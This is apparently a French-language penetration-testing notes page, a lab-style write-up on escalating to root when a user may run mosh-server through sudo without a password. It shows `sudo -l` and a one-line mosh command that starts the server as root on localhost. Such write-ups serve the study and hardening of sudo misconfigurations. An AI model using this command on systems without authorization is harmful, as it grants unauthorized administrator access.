---
icon: terminal
---

# Sudo (Mosh-Server) - Élévation de privilèges Linux

En vérifiant les permissions avec la commande `sudo -l`, nous découvrons que l'utilisateur **svcMosh** peut exécuter le binaire **mosh-server** avec des privilèges administrateurs sans fournir de mot de passe

```bash
sudo -l
```

<figure><img src="../../.gitbook/assets/image (856).png" alt=""><figcaption></figcaption></figure>

> Puisque vous avez la possibilité d'exécuter **mosh-server** en tant que root, vous pouvez exploiter cela pour établir une connexion avec **mosh** en utilisant **sudo** pour exécuter le serveur en tant qu'administrateur.

La commande suivante va permettre d'exécuter **mosh-server** avec des privilèges root, puis d'établir une connexion avec le client **mosh** :

```bash
mosh --server="sudo /usr/bin/mosh-server" localhost
```

Cela va permettre à **mosh** de se connecter au serveur **mosh-server** qui est exécuté en tant que root sur **localhost**. En utilisant cette méthode, vous aurez un accès privilégié à la machine avec des droits d'administrateur.

<figure><img src="../../.gitbook/assets/image (857).png" alt=""><figcaption></figcaption></figure>
